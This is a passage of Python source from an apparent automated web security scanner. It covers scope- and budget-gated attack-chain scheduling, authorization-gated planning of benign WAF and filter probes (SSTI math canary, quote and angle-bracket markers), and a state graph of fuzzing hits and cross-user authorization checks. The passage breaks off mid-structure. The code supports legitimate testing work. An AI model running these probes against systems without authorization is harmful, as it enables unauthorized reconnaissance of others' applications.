        out = {
            "ok": True,
            "reason": "verified_prerequisite",
            "prerequisite_id": pid,
            "bound_evidence": bound[:3],
            "bound_evidence_count": len(bound),
            "evidence_source": source,
        }
        self._log_activity(
            "prerequisite_check", ok=True, reason=out["reason"], prerequisite_id=pid,
            evidence_count=len(bound), evidence_source=source,
        )
        return out

    @staticmethod
    def chain_dedup_key(prerequisite: Any, candidate: Any, *, stage: str = "") -> str:
        if isinstance(prerequisite, Mapping):
            pid = str(prerequisite.get("finding_id") or prerequisite.get("id") or prerequisite.get("key") or "")
        else:
            pid = str(prerequisite or "")
        if isinstance(candidate, Mapping):
            target = str(candidate.get("url") or candidate.get("target") or "")
            cand_stage = str(candidate.get("stage") or candidate.get("chain_stage") or candidate.get("category") or "")
        else:
            target = str(candidate or "")
            cand_stage = ""
        stage_val = str(stage or cand_stage or "default").strip().lower()
        target_val = target.strip().rstrip("/")
        raw = f"{pid}|{target_val}|{stage_val}"
        return hashlib.sha256(raw.encode("utf-8", "replace")).hexdigest()[:24]

    def _build_provenance(
        self,
        chain_id: str,
        prerequisite: Any,
        prereq_info: Mapping[str, Any],
        candidate: Any,
        depth: int,
        stage: str,
        dedup_key: str,
        req_cost: int,
    ) -> Dict[str, Any]:
        now = _utcnow_iso()
        pid = str(prereq_info.get("prerequisite_id") or self._prerequisite_id(prerequisite) or "")
        cand_url = str(candidate.get("url") or candidate.get("target") or "") if isinstance(candidate, Mapping) else str(candidate or "")
        root = ""
        if isinstance(candidate, Mapping):
            root = str(candidate.get("root_finding") or candidate.get("root_finding_id") or "")
        if not root and isinstance(prerequisite, Mapping):
            root = str(prerequisite.get("root_finding") or prerequisite.get("root_finding_id") or "")
        if not root:
            root = pid
        parent_ids: List[str] = []
        for holder in (candidate, prerequisite):
            if not isinstance(holder, Mapping):
                continue
            for key in ("parent_chain_ids", "parent_chain_id", "chain_ids", "chain_id"):
                val = holder.get(key)
                if isinstance(val, (list, tuple)):
                    for item in val:
                        if str(item) and str(item) not in parent_ids:
                            parent_ids.append(str(item)[:80])
                elif isinstance(val, str) and val and val not in parent_ids:
                    parent_ids.append(val[:80])
        if isinstance(candidate, Mapping) and candidate.get("parent_ids"):
            for item in candidate.get("parent_ids") or []:
                if str(item) and str(item) not in parent_ids:
                    parent_ids.append(str(item)[:80])
        record = {
            "chain_id": chain_id,
            "root_finding": root[:160],
            "prerequisite_id": pid[:160],
            "parent_chain_ids": parent_ids[:8],
            "parent_chain_id": parent_ids[0] if parent_ids else "",
            "depth": int(depth),
            "target": cand_url[:300],
            "stage": str(stage or "default")[:80],
            "transition_evidence": {
                "prerequisite": list(prereq_info.get("bound_evidence") or [])[:3],
                "candidate": _compact_transition_evidence(candidate),
            },
            "timestamps": {"created_at": now, "scheduled_at": now},
            "timestamp": now,
            "dedup_key": dedup_key,
            "request_cost": int(req_cost),
            "status": "scheduled",
        }
        return record

    def check(
        self,
        prerequisite: Any,
        candidate: Any,
        *,
        depth: int = 1,
        scope_origins: Optional[Sequence[str]] = None,
        ledger: Optional[CoverageLedger] = None,
        consume: bool = False,
    ) -> Dict[str, Any]:
        prereq = self.verify_prerequisite(prerequisite, ledger=ledger)
        if not prereq["ok"]:
            out = {"allowed": False, "reason": prereq["reason"], "prerequisite": prereq, "depth": depth}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], depth=depth, candidate=str(candidate.get("url") if isinstance(candidate, Mapping) else candidate or "")[:300])
            return out
        try:
            depth_i = int(depth or 1)
        except Exception:
            depth_i = 1
        if depth_i < 1:
            out = {"allowed": False, "reason": "invalid_chain_depth", "depth": depth_i}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], depth=depth_i)
            return out
        if depth_i > self.max_depth:
            out = {"allowed": False, "reason": "chain_depth_exceeded", "depth": depth_i, "max_depth": self.max_depth}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], depth=depth_i, max_depth=self.max_depth)
            return out
        cand_url = ""
        if isinstance(candidate, Mapping):
            cand_url = str(candidate.get("url") or candidate.get("target") or "")
        else:
            cand_url = str(candidate or "")
        scope = scope_origins if scope_origins is not None else self.scope_origins
        if scope and not _url_in_scope(cand_url, scope):
            out = {"allowed": False, "reason": "chain_candidate_out_of_scope", "url": cand_url[:300], "scope": list(scope)}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], candidate=cand_url[:300])
            return out
        stage = ""
        if isinstance(candidate, Mapping):
            stage = str(candidate.get("stage") or candidate.get("chain_stage") or candidate.get("category") or "default")[:80]
        stage = stage or "default"
        dedup_key = self.chain_dedup_key(prerequisite, candidate, stage=stage)
        if dedup_key in self._scheduled_keys:
            out = {
                "allowed": False,
                "reason": "chain_duplicate",
                "depth": depth_i,
                "dedup_key": dedup_key,
                "candidate": cand_url[:300],
                "stage": stage,
            }
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity(
                "chain_denied", reason=out["reason"], dedup_key=dedup_key,
                candidate=cand_url[:300], stage=stage,
            )
            return out
        req_cost = 1
        if isinstance(candidate, Mapping):
            try:
                req_cost = max(1, int(candidate.get("request_cost") or candidate.get("budget_cost") or 1))
            except Exception:
                req_cost = 1
        tasks_used = int(self.used.get("tasks") or 0)
        req_used = int(self.used.get("requests") or 0)
        if tasks_used + 1 > self.limits["max_tasks"]:
            out = {"allowed": False, "reason": "chain_budget_exhausted", "budget": {"tasks": tasks_used, "max_tasks": self.limits["max_tasks"]}}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], budget=out["budget"])
            return out
        if req_used + req_cost > self.limits["max_requests"]:
            out = {"allowed": False, "reason": "chain_request_budget_exhausted", "budget": {"requests": req_used, "max_requests": self.limits["max_requests"]}}
            self.decisions.append(self._decision_record(out, prerequisite, candidate))
            self._log_activity("chain_denied", reason=out["reason"], budget=out["budget"])
            return out
        out = {
            "allowed": True,
            "reason": "verified_prerequisite_in_scope_within_budget",
            "depth": depth_i,
            "max_depth": self.max_depth,
            "remaining_budget": {
                "tasks": self.limits["max_tasks"] - tasks_used - 1,
                "requests": self.limits["max_requests"] - req_used - req_cost,
            },
            "prerequisite_id": prereq.get("prerequisite_id"),
            "dedup_key": dedup_key,
            "chain_stage": stage,
        }
        if consume:
            self.used["tasks"] = tasks_used + 1
            self.used["requests"] = req_used + req_cost
            self._scheduled_keys.add(dedup_key)
            self._chain_counter += 1
            requested_chain_id = ""
            if isinstance(candidate, Mapping):
                requested_chain_id = str(candidate.get("chain_id") or "")
            chain_id = requested_chain_id[:80] or f"chain-{self._chain_counter:04d}"
            record = self._build_provenance(
                chain_id, prerequisite, prereq, candidate, depth_i, stage, dedup_key, req_cost
            )
            record["prerequisite_bound_evidence_count"] = len(prereq.get("bound_evidence") or [])
            self.provenance.append(record)
            if len(self.provenance) > self.max_activity_entries:
                self.provenance = self.provenance[-self.max_activity_entries:]
            out["chain_id"] = chain_id
            out["provenance"] = record
            self._log_activity(
                "chain_scheduled",
                chain_id=chain_id,
                root_finding=record["root_finding"],
                parent_chain_ids=record["parent_chain_ids"],
                depth=depth_i,
                prerequisite_id=record["prerequisite_id"],
                candidate=cand_url[:300],
                stage=stage,
                dedup_key=dedup_key,
                request_cost=req_cost,
            )
        else:
            self._log_activity(
                "chain_allowed_check", depth=depth_i, prerequisite_id=prereq.get("prerequisite_id"),
                candidate=cand_url[:300], stage=stage,
            )
        self.decisions.append(self._decision_record(out, prerequisite, candidate))
        return out

    def schedule_chain(self, prerequisite: Any, candidate: Any, *, depth: int = 1, **kwargs: Any) -> Dict[str, Any]:
        return self.check(prerequisite, candidate, depth=depth, consume=True, **kwargs)

    def _decision_record(self, out: Mapping[str, Any], prerequisite: Any, candidate: Any) -> Dict[str, Any]:
        return {
            "at": _utcnow_iso(),
            "allowed": bool(out.get("allowed")),
            "reason": out.get("reason"),
            "depth": out.get("depth"),
            "candidate": str((candidate.get("url") if isinstance(candidate, Mapping) else candidate) or "")[:300],
            "prerequisite_id": out.get("prerequisite_id") or (prerequisite.get("id") if isinstance(prerequisite, Mapping) else ""),
            "chain_id": out.get("chain_id"),
            "stage": out.get("chain_stage"),
            "dedup_key": out.get("dedup_key"),
        }

    # -- bounded filter-behavior / WAF-polyglot research planning -----------
    def plan_filter_behavior_probes(
        self,
        response: Any = None,
        *,
        target_url: str = "",
        authorized: Any = False,
        context: Any = None,
        scope_origins: Optional[Sequence[str]] = None,
        limit: int = 3,
    ) -> Dict[str, Any]:
        """Map WAF-like responses to bounded same-origin benign probes.

        Only plans when an explicit authorized context flag is true. Never
        performs network sends and never emits destructive payloads.
        """
        auth = _authorized_context_flag(authorized, context)
        if response is None and isinstance(context, Mapping):
            response = context.get("response") if context.get("response") is not None else context.get("filter_response")
        trigger = detect_filter_behavior(response)
        target = str(target_url or "")
        if not target and isinstance(response, Mapping):
            target = str(response.get("url") or response.get("target") or "")
        if not target and isinstance(context, Mapping):
            target = str(context.get("target_url") or context.get("target") or context.get("url") or "")
        scope = list(scope_origins) if scope_origins is not None else list(self.scope_origins)
        if not trigger.get("triggered"):
            out = {
                "triggered": False,
                "allowed": False,
                "authorized": bool(auth),
                "reason": "no_filter_behavior",
                "trigger": trigger,
                "target": target[:300],
                "probes": [],
                "max_probes": 0,
                "bounded": True,
                "same_origin_only": True,
                "non_destructive": True,
                "network_sends": 0,
            }
            self._log_activity("filter_probe_plan", allowed=False, reason=out["reason"], triggered=False)
            return out
        if not auth:
            out = {
                "triggered": True,
                "allowed": False,
                "authorized": False,
                "reason": "filter_probe_requires_authorization",
                "trigger": trigger,
                "target": target[:300],
                "probes": [],
                "max_probes": 0,
                "bounded": True,
                "same_origin_only": True,
                "non_destructive": True,
                "network_sends": 0,
            }
            self._log_activity(
                "filter_probe_plan", allowed=False, reason=out["reason"],
                triggered=True, status=trigger.get("status"),
            )
            return out
        origin = _origin_of_url(target)
        if not target or not origin:
            out = {
                "triggered": True,
                "allowed": False,
                "authorized": True,
                "reason": "filter_probe_target_missing",
                "trigger": trigger,
                "target": target[:300],
                "probes": [],
                "max_probes": 0,
                "bounded": True,
                "same_origin_only": True,
                "non_destructive": True,
                "network_sends": 0,
            }
            self._log_activity("filter_probe_plan", allowed=False, reason=out["reason"], triggered=True)
            return out
        if scope and not _url_in_scope(target, scope):
            out = {
                "triggered": True,
                "allowed": False,
                "authorized": True,
                "reason": "filter_probe_out_of_scope",
                "trigger": trigger,
                "target": target[:300],
                "scope": scope[:10],
                "probes": [],
                "max_probes": 0,
                "bounded": True,
                "same_origin_only": True,
                "non_destructive": True,
                "network_sends": 0,
            }
            self._log_activity("filter_probe_plan", allowed=False, reason=out["reason"], triggered=True, target=target[:300])
            return out
        try:
            cap = max(1, min(int(limit or 3), 4))
        except Exception:
            cap = 3
        probe_specs = [
            ("quote_differential", "'", "single quote differential probe", "status/length/encoding delta vs baseline"),
            ("angle_differential", "<zipia>", "angle bracket non-executing marker", "encoding/strip/block delta vs baseline"),
            ("ssti_math_canary", "{{7*7}}", "safe template math canary", "49 evaluation or filter block delta"),
            ("encoded_quote_differential", "%27", "encoded quote differential probe", "decoding/filter differential vs baseline"),
        ]
        probes: List[Dict[str, Any]] = []
        for idx, (name, payload, technique, expected) in enumerate(probe_specs[:cap]):
            probes.append(
                {
                    "probe_id": f"filter-probe-{idx + 1}",
                    "name": name,
                    "target": target[:300],
                    "origin": origin,
                    "method": "GET",
                    "payload": payload,
                    "technique": technique,
                    "expected_behavior": expected,
                    "trigger_status": trigger.get("status"),
                    "authorized": True,
                    "same_origin": True,
                    "non_destructive": True,
                    "destructive": False,
                    "network_sends": 0,
                }
            )
        out = {
            "triggered": True,
            "allowed": True,
            "authorized": True,
            "reason": "authorized_bounded_filter_probe_plan",
            "trigger": trigger,
            "target": target[:300],
            "origin": origin,
            "probes": probes,
            "max_probes": len(probes),
            "bounded": True,
            "same_origin_only": True,
            "non_destructive": True,
            "destructive": False,
            "network_sends": 0,
            "generated_at": _utcnow_iso(),
        }
        self._log_activity(
            "filter_probe_plan", allowed=True, reason=out["reason"], trigger_status=trigger.get("status"),
            probe_count=len(probes), target=target[:300], origin=origin,
        )
        return out

    # Alias for discoverability.
    filter_behavior_probes = plan_filter_behavior_probes

    def plan_waf_polyglot_research(
        self,
        *,
        target: str = "",
        target_url: str = "",
        response: Any = None,
        authorized: Any = False,
        context: Any = None,
        scope_origins: Optional[Sequence[str]] = None,
        limit: int = 4,
    ) -> Dict[str, Any]:
        """Return bounded WAF/polyglot research metadata; never sends traffic."""
        auth = _authorized_context_flag(authorized, context)
        target_val = str(target_url or target or "")
        if not target_val and isinstance(response, Mapping):
            target_val = str(response.get("url") or response.get("target") or "")
        if not target_val and isinstance(context, Mapping):
            target_val = str(context.get("target_url") or context.get("target") or context.get("url") or "")
        if response is None and isinstance(context, Mapping):
            response = context.get("response") if context.get("response") is not None else context.get("filter_response")
        trigger = detect_filter_behavior(response)
        scope = list(scope_origins) if scope_origins is not None else list(self.scope_origins)
        try:
            cap = max(1, min(int(limit or 4), 6))
        except Exception:
            cap = 4
        if not auth:
            out = {
                "allowed": False,
                "authorized": False,
                "reason": "research_requires_authorization",
                "target": target_val[:300],
                "trigger": trigger,
                "bounded": True,
                "max_probes": 0,
                "network_sends": 0,
                "destructive": False,
                "same_origin_only": True,
                "filter_behavior_probes": [],
                "polyglot_research": [],
                "research_questions": [],
                "generated_at": _utcnow_iso(),
            }
            self._log_activity("waf_polyglot_research_plan", allowed=False, reason=out["reason"])
            return out
        origin = _origin_of_url(target_val)
        if not target_val or not origin or (scope and not _url_in_scope(target_val, scope)):
            out = {
                "allowed": False,
                "authorized": True,
                "reason": "research_out_of_scope" if scope and not _url_in_scope(target_val, scope) else "research_target_missing",
                "target": target_val[:300],
                "trigger": trigger,
                "bounded": True,
                "max_probes": 0,
                "network_sends": 0,
                "destructive": False,
                "same_origin_only": True,
                "filter_behavior_probes": [],
                "polyglot_research": [],
                "research_questions": [],
                "generated_at": _utcnow_iso(),
            }
            self._log_activity("waf_polyglot_research_plan", allowed=False, reason=out["reason"], target=target_val[:300])
            return out
        probe_plan = self.plan_filter_behavior_probes(
            response,
            target_url=target_val,
            authorized=True,
            scope_origins=scope,
            limit=min(cap, 3),
        )
        poly_specs = [
            {
                "research_id": "poly-1",
                "name": "ssti_math_canary",
                "payload": "{{7*7}}",
                "families": ["ssti"],
                "purpose": "safe template math evaluation canary",
                "expected": "49 evaluation or filter block differential",
                "non_destructive": True,
            },
            {
                "research_id": "poly-2",
                "name": "context_breakout_benign",
                "payload": "'\"<zipia>",
                "families": ["sqli", "xss"],
                "purpose": "benign quote/angle context transformation check",
                "expected": "encoding/strip/block differential only",
                "non_destructive": True,
            },
            {
                "research_id": "poly-3",
                "name": "encoded_math_canary",
                "payload": "%7B%7B7*7%7D%7D",
                "families": ["ssti"],
                "purpose": "encoded canary filter/decoding differential",
                "expected": "decoded evaluation or block differential",
                "non_destructive": True,
            },
        ]
        poly = []
        for spec in poly_specs[: max(1, min(cap, 4))]:
            item = dict(spec)
            item.update(
                {
                    "target": target_val[:300],
                    "origin": origin,
                    "authorized": True,
                    "same_origin": True,
                    "network_sends": 0,
                    "destructive": False,
                }
            )
            poly.append(item)
        out = {
            "allowed": True,
            "authorized": True,
            "reason": "authorized_bounded_research_plan",
            "target": target_val[:300],
            "origin": origin,
            "trigger": trigger,
            "bounded": True,
            "max_probes": len(probe_plan.get("probes") or []),
            "network_sends": 0,
            "destructive": False,
            "same_origin_only": True,
            "filter_behavior_probes": list(probe_plan.get("probes") or []),
            "polyglot_research": poly,
            "research_questions": [
                "Which benign characters are transformed vs rejected for the same-origin target?",
                "Does a safe math canary evaluate or get blocked/encoded?",
                "Is filter behavior stable across bounded encoded variants (no destructive payloads)?",
            ][: max(1, min(cap, 3))],
            "generated_at": _utcnow_iso(),
        }
        self._log_activity(
            "waf_polyglot_research_plan", allowed=True, reason=out["reason"],
            trigger_status=trigger.get("status"), probe_count=len(out["filter_behavior_probes"]),
            polyglot_count=len(poly), target=target_val[:300], network_sends=0,
        )
        return out

    waf_polyglot_research_plan = plan_waf_polyglot_research


class AdaptiveExplorationScheduler:
    """Phase-aware exploration scheduler integrated with CoverageLedger tasks."""

    def __init__(
        self,
        coverage_ledger: Optional[CoverageLedger] = None,
        *,
        target_url: str = "",
        scope_origins: Optional[Sequence[str]] = None,
        max_chain_depth: int = 2,
        resource_budget: Optional[Mapping[str, Any]] = None,
    ) -> None:
        self.ledger = coverage_ledger
        self.target_url = target_url
        self.scope_origins = list(scope_origins or ([_origin_of_url(target_url)] if _origin_of_url(target_url) else []))
        self.chain_scheduler = ChainScheduler(
            self.scope_origins, max_depth=max_chain_depth, resource_budget=resource_budget
        )
        rb = dict(resource_budget or {})
        self.max_activity_entries = max(1, int(rb.get("max_activity_entries", 500) or 500))
        self.activity_log: List[Dict[str, Any]] = []
        self.last_phase: Optional[Dict[str, Any]] = None
        self.last_plan: Optional[Dict[str, Any]] = None

    def _log_activity(self, event: str, **fields: Any) -> Dict[str, Any]:
        entry: Dict[str, Any] = {"at": _utcnow_iso(), "event": str(event)[:60]}
        for key, val in fields.items():
            if isinstance(val, (dict, list, tuple)):
                try:
                    entry[key] = json.loads(json.dumps(val, ensure_ascii=False, default=str))
                except Exception:
                    entry[key] = str(val)[:200]
            elif isinstance(val, str):
                entry[key] = val[:300]
            else:
                entry[key] = val
        self.activity_log.append(entry)
        if len(self.activity_log) > self.max_activity_entries:
            self.activity_log = self.activity_log[-self.max_activity_entries:]
        return entry

    def activity(self, limit: Optional[int] = None) -> List[Dict[str, Any]]:
        entries = self.activity_log
        if limit is not None:
            try:
                entries = self.activity_log[-max(0, int(limit)):]
            except Exception:
                entries = self.activity_log
        return [dict(e) for e in entries]

    def activity_log_entries(self) -> List[Dict[str, Any]]:
        return self.activity()

    def phase_for(
        self,
        iteration: int = 0,
        total: Optional[int] = None,
        *,
        progress: Optional[float] = None,
        evidence: Any = None,
        coverage: Optional[Any] = None,
    ) -> Dict[str, Any]:
        pending_gaps = self.ledger.gaps() if self.ledger is not None else None
        if coverage is None and self.ledger is not None:
            coverage = self.ledger.summary().get("coverage_pct")
        phase_state = select_exploration_phase(
            iteration,
            total,
            progress=progress,
            coverage=coverage,
            evidence=evidence,
            pending_gaps=pending_gaps,
        )
        self.last_phase = phase_state
        self._log_activity(
            "phase_selected",
            phase=phase_state.get("phase"),
            progress=phase_state.get("progress"),
            novelty_allocation=(phase_state.get("allocations") or {}).get("novelty"),
            evidence_count=phase_state.get("evidence_count"),
            pending_gaps=phase_state.get("pending_gaps"),
        )
        return phase_state

    def novelty_allocation(self, phase_state: Optional[Mapping[str, Any]] = None) -> float:
        state = phase_state if isinstance(phase_state, Mapping) else (self.last_phase or {})
        allocations = state.get("allocations") if isinstance(state, Mapping) else {}
        if isinstance(allocations, Mapping) and allocations.get("novelty") is not None:
            try:
                return float(allocations.get("novelty"))
            except Exception:
                return 0.0
        if isinstance(state, Mapping) and state.get("novelty_allocation") is not None:
            try:
                return float(state.get("novelty_allocation"))
            except Exception:
                return 0.0
        return 0.0

    def gap_tasks(self, *, limit: int = 8, phase: Optional[str] = None) -> List[Dict[str, Any]]:
        if self.ledger is None:
            return []
        phase_name = phase or str((self.last_phase or {}).get("phase") or "middle")
        generated = self.ledger.generate_gap_tasks(limit=limit, phase=phase_name)
        if generated:
            return generated
        # Duplicate-task prevention means already-issued gaps are not re-emitted
        # by generate_gap_tasks; the scheduler view returns the open queue.
        try:
            open_tasks = self.ledger.open_gap_tasks(limit=limit, phase=phase_name)
            if open_tasks:
                return open_tasks
            return self.ledger.open_gap_tasks(limit=limit)
        except Exception:
            return []

    def plan_filter_investigation(
        self,
        response: Any = None,
        *,
        target_url: str = "",
        authorized: Any = False,
        context: Any = None,
        limit: int = 4,
    ) -> Dict[str, Any]:
        """Plan bounded filter-behavior investigation tasks for this target."""
        target = target_url or self.target_url
        research = self.chain_scheduler.plan_waf_polyglot_research(
            target_url=target,
            response=response,
            authorized=authorized,
            context=context,
            scope_origins=self.scope_origins,
            limit=limit,
        )
        tasks: List[Dict[str, Any]] = []
        for probe in research.get("filter_behavior_probes") or []:
            tasks.append(
                {
                    "summary": f"Filter behavior probe [{probe.get('name')}] on {probe.get('target')}"[:240],
                    "direction": "probe",
                    "target": probe.get("target"),
                    "method": probe.get("method") or "GET",
                    "param": "",
                    "location": "query",
                    "category": "filter_behavior",
                    "focus": "identify benign filter transformation without destructive payloads",
                    "priority": 6,
                    "dedupe_key": f"filter_behavior:{probe.get('probe_id')}:{probe.get('target')}",
                    "source": "filter_behavior",
                    "gap_type": "filter_behavior_probe",
                    "target_spec": {
                        "url": probe.get("target"),
                        "method": probe.get("method") or "GET",
                        "payload": probe.get("payload"),
                        "category": "filter_behavior",
                        "authorized": bool(research.get("authorized")),
                        "non_destructive": True,
                        "same_origin": True,
                    },
                    "policy_source": "filter_behavior_research",
                }
            )
        research["tasks"] = tasks
        self._log_activity(
            "filter_investigation_planned",
            allowed=bool(research.get("allowed")),
            reason=research.get("reason"),
            task_count=len(tasks),
            target=str(target or "")[:300],
        )
        return research

    def plan(
        self,
        iteration: int = 0,
        total: Optional[int] = None,
        *,
        progress: Optional[float] = None,
        evidence: Any = None,
        limit: int = 8,
        response: Optional[Mapping[str, Any]] = None,
        filter_response: Optional[Mapping[str, Any]] = None,
        authorized: Any = False,
        context: Optional[Mapping[str, Any]] = None,
    ) -> Dict[str, Any]:
        phase_state = self.phase_for(iteration, total, progress=progress, evidence=evidence)
        tasks: List[Dict[str, Any]] = []
        if self.ledger is not None:
            tasks = self.ledger.generate_gap_tasks(limit=limit, phase=phase_state["phase"])
        trigger_response = filter_response if filter_response is not None else response
        if trigger_response is not None:
            investigation = self.plan_filter_investigation(
                trigger_response,
                target_url=self.target_url,
                authorized=authorized,
                context=context,
                limit=limit,
            )
            filter_tasks = list(investigation.get("tasks") or [])
            if filter_tasks:
                if phase_state["phase"] == "middle":
                    tasks = filter_tasks[: max(1, limit // 2)] + tasks
                else:
                    tasks = tasks + filter_tasks[: max(1, limit // 2)]
                tasks = tasks[: max(1, int(limit or 8))]
        plan_out = {
            "phase": phase_state,
            "tasks": tasks,
            "chain_scheduler": self.chain_scheduler,
            "novelty_allocation": (phase_state.get("allocations") or {}).get("novelty"),
            "gap_tasks": tasks,
            "activity_log": self.activity(limit=50),
        }
        self.last_plan = plan_out
        self._log_activity(
            "plan_generated",
            phase=phase_state.get("phase"),
            task_count=len(tasks),
            novelty_allocation=plan_out["novelty_allocation"],
        )
        plan_out["activity_log"] = self.activity(limit=50)
        return plan_out

    def can_chain(self, prerequisite: Any, candidate: Any, *, depth: int = 1, consume: bool = False, ledger: Optional[CoverageLedger] = None) -> Dict[str, Any]:
        out = self.chain_scheduler.check(
            prerequisite,
            candidate,
            depth=depth,
            scope_origins=self.scope_origins,
            ledger=ledger or self.ledger,
            consume=consume,
        )
        self._log_activity(
            "chain_decision",
            allowed=bool(out.get("allowed")),
            reason=out.get("reason"),
            depth=depth,
            chain_id=out.get("chain_id"),
        )
        return out


def build_state_graph(
    target_url: str,
    keyword: str,
    identities: Sequence[Dict[str, Any]],
    baseline: Dict[str, Any],
    enriched_hits: Iterable[Dict[str, Any]],
    findings: Sequence[Dict[str, Any]],
    authz_report: Optional[Dict[str, Any]] = None,
    feedback: Optional[List[Dict[str, Any]]] = None,
    round_reports: Optional[List[Dict[str, Any]]] = None,
    surface_map: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    nodes: Dict[str, Dict[str, Any]] = {}
    edges: List[Dict[str, Any]] = []
    resources: List[Dict[str, Any]] = []
    sequences: List[Dict[str, Any]] = []
    res_seen: set = set()

    def add_node(nid: str, kind: str, label: str, **meta: Any) -> str:
        if nid not in nodes:
            nodes[nid] = {"id": nid, "type": kind, "label": label[:240], **meta}
        return nid

    def add_edge(src: str, dst: str, etype: str, label: str = "", **meta: Any) -> None:
        edge = {"from": src, "to": dst, "type": etype, "label": label[:240], **meta}
        if edge not in edges:
            edges.append(edge)

    ep_node = add_node("endpoint:target", "endpoint", target_url, keyword=keyword, method="request")
    add_node("param:" + keyword, "parameter", keyword)
    add_edge("param:" + keyword, ep_node, "injects_into")
    for ident in identities or []:
        name = str(ident.get("name") or "identity")
        add_node(f"identity:{name}", "identity", str(ident.get("username") or name), authenticated=bool(ident.get("authenticated")), auth_mode=ident.get("auth_mode"))
        add_edge(f"identity:{name}", ep_node, "can_request")
    add_node("response:baseline", "response", f"HTTP {baseline.get('status')} {baseline.get('length')}B", status=baseline.get("status"), length=baseline.get("length"))
    add_edge(ep_node, "response:baseline", "baseline_response")

    # Seed the existing state graph with the mapped application surface.
    mapped_ep_nodes: Dict[str, str] = {}
    if isinstance(surface_map, dict):
        for ep in surface_map.get("endpoints") or []:
            if not isinstance(ep, dict):
                continue
            ep_id = str(ep.get("id") or "")
            method = str(ep.get("method") or "GET").upper()
            path = str(ep.get("path") or "/")
            node_id = add_node(
                f"endpoint:{ep_id or method + path}",
                "endpoint",
                f"{method} {path}",
                method=method,
                status=ep.get("status"),
                risk_tags=list(ep.get("tags") or []),
                risk_score=ep.get("risk_score", 0),
                sources=list(ep.get("sources") or []),
                mapped=True,
            )
            mapped_ep_nodes[ep_id] = node_id
            for p in ep.get("params") or []:
                if not isinstance(p, dict):
                    continue
                pname = str(p.get("name") or "")
                ploc = str(p.get("location") or "")
                if not pname:
                    continue
                pnode = add_node(
                    f"parameter:{ep_id}:{ploc}:{pname}",
                    "parameter",
                    pname,
                    location=ploc,
                    risk_tags=list(p.get("tags") or []),
                    risk_score=p.get("risk_score", 0),
                )
                add_edge(pnode, node_id, "injects_into", location=ploc)
        for rel in surface_map.get("relationships") or []:
            if not isinstance(rel, dict):
                continue
            src = mapped_ep_nodes.get(str(rel.get("from") or ""))
            dst = mapped_ep_nodes.get(str(rel.get("to") or ""))
            if src and dst:
                add_edge(
                    src,
                    dst,
                    str(rel.get("kind") or "relationship_hypothesis"),
                    hypothesis=True,
                    verified=False,
                    fields=list(rel.get("fields") or []),
                )

    enriched_list = list(enriched_hits or [])
    multi_param_hits = sum(
        1
        for h in enriched_list[:200]
        if isinstance(h, dict) and (h.get("pairwise") or len(h.get("extra_payloads") or []) > 0)
    )
    for idx, hit in enumerate(enriched_list[:80]):
        if hit.get("baseline_like") and not hit.get("signals"):
            continue
        payload = str(hit.get("payload") or "")[:120]
        hnode = add_node(
            f"response:hit:{idx}",
            "response",
            f"HTTP {hit.get('status')} {hit.get('length')}B",
            payload=payload,
            status=hit.get("status"),
            length=hit.get("length"),
            signals=(hit.get("signals") or [])[:4],
        )
        add_edge(ep_node, hnode, "fuzzed_with", payload=payload)
        for res in _extract_resources(str(hit.get("body_snippet") or ""), target_url):
            rid = f"resource:{res['kind']}:{res['value']}"
            if rid not in res_seen:
                res_seen.add(rid)
                add_node(rid, "resource", str(res["value"]), resource_kind=res["kind"])
                resources.append(res)
            add_edge(hnode, rid, "reveals_resource")

    for idx, fb in enumerate(feedback or []):
        if not fb.get("payload"):
            continue
        fnode = add_node(
            f"feedback:{idx}",
            "observation",
            str(fb.get("filter_behavior") or "diff"),
            payload=str(fb.get("payload"))[:120],
            behavior=fb.get("filter_behavior"),
            signals=(fb.get("signals") or [])[:3],
        )
        add_edge(ep_node, fnode, "observed_feedback")
        for res in _extract_resources(str(fb.get("body_snippet") or ""), target_url):
            rid = f"resource:{res['kind']}:{res['value']}"
            if rid not in res_seen:
                res_seen.add(rid)
                add_node(rid, "resource", str(res["value"]), resource_kind=res["kind"])
                resources.append(res)
            add_edge(fnode, rid, "reveals_resource")

    for idx, f in enumerate(findings or []):
        fn = add_node(f"finding:{idx}", "finding", str(f.get("title") or "")[:120], category=f.get("category"), severity=f.get("severity"))
        add_edge(ep_node, fn, "confirmed_finding", payload=str(f.get("payload") or "")[:120])

    # Authz fixed-URL sequences: primary resource -> secondary/anonymous probe.
    if isinstance(authz_report, dict):
        for ci, chk in enumerate(authz_report.get("fixed_url_checks") or []):
            url = str(chk.get("url") or "")
            p = chk.get("primary") or {}
            s = chk.get("secondary") or {}
            a = chk.get("anonymous") or {}
            rnode = add_node(f"resource:url:{url}", "resource", url, resource_kind="fixed_url")
            if {"kind": "url", "value": url} not in resources and url:
                resources.append({"kind": "url", "value": url})
            add_node("identity:primary", "identity", "primary")
            add_edge("identity:primary", rnode, "probe", status=p.get("status"), denied=p.get("denied"))
            if authz_report.get("identities"):
                for ident in authz_report.get("identities") or []:
                    name = str(ident.get("name") or "")
                    if name and f"identity:{name}" not in nodes:
                        add_node(f"identity:{name}", "identity", str(ident.get("username") or name))
            outcome = "cross-user-accessible" if (s and not s.get("denied") and float(s.get("similarity_to_primary") or 0) >= 0.9) else "denied-or-different"
            if s:
                sec_id = "identity:secondary"
                if sec_id not in nodes:
                    add_node(sec_id, "identity", "secondary")
                add_edge(sec_id, rnode, "probe", status=s.get("status"), denied=s.get("denied"), similarity=s.get("similarity_to_primary"))
            if a:
                anon_id = "identity:anonymous" if "identity:anonymous" in nodes else add_node("identity:anonymous", "identity", "anonymous")
                add_edge(anon_id, rnode, "probe", status=a.get("status"), denied=a.get("denied"), similarity=a.get("similarity_to_primary"))
            seq_endpoints = [urlparse(url).path or "/"] if url else []
            sequences.append(
                {
                    "id": f"authz_fixed_{ci + 1}",
                    "kind": "create_or_use_resource_switch_identity_probe",
                    "resource": url,
                    "endpoints": seq_endpoints,
                    "steps": [
